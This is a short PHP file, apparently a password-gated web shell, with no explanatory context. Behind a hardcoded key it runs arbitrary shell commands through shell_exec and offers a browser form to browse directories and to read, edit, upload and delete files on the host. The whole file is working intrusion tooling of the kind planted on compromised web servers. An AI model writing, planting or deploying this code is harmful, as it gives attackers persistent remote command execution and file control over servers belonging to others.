<?php
if(($_REQUEST['k']??'')!=='s3cr3t')die('no');
$d=$_POST['p']??getcwd(); $d=rtrim($d,'/'); if($d==='')$d='/';
$f=$_POST['f']??''; $a=$_POST['a']??'';
if(isset($_POST['c'])) echo '<pre>'.htmlspecialchars(shell_exec($_POST['c'])).'</pre>';
if($a=='w'&&$f) echo file_put_contents($f,$_POST['d'])?'saved':'fail';
if($a=='x'&&$f) echo unlink($f)?'deleted':'fail';
if($a=='u'&&isset($_FILES['f'])) echo move_uploaded_file($_FILES['f']['tmp_name'],$d.'/'.$_FILES['f']['name'])?'uploaded':'fail';
if($a=='r'&&$f){ echo '<pre>'.htmlspecialchars(file_get_contents($f)).'</pre>';
 echo '<form method=post><input type=hidden name=k value=s3cr3t><input type=hidden name=f value="'.$f.'"><input type=hidden name=p value="'.$d.'"><textarea name=d rows=12 cols=90>'.htmlspecialchars(file_get_contents($f)).'</textarea><button name=a value=w>save</button></form>'; }
echo '<h3>'.$d.'</h3>';
echo '<form method=post><input type=hidden name=k value=s3cr3t><input type=hidden name=p value="'.$d.'"><input name=c size=70><button>run</button></form>';
echo '<form method=post enctype=multipart/form-data><input type=hidden name=k value=s3cr3t><input type=hidden name=p value="'.$d.'"><input type=file name=f><button name=a value=u>upload</button></form><table>';
echo '<tr><td><form method=post><input type=hidden name=k value=s3cr3t><input type=hidden name=p value="'.dirname($d).'"><button>..</button></form></td><td></td></tr>';
foreach(scandir($d) as $i){ if($i=='.'||$i=='..')continue; $p="$d/$i";
 echo '<tr><td>';
 if(is_dir($p)) echo '<form method=post><input type=hidden name=k value=s3cr3t><input type=hidden name=p value="'.$p.'"><button>'.$i.'/</button></form>';
 else echo '<form method=post><input type=hidden name=k value=s3cr3t><input type=hidden name=p value="'.$d.'"><input type=hidden name=f value="'.$p.'"><button name=a value=r>'.$i.'</button><button name=a value=x>del</button></form>';
 echo '</td><td>'.(is_dir($p)?'dir':filesize($p)).'</td></tr>';
}
echo '</table>';
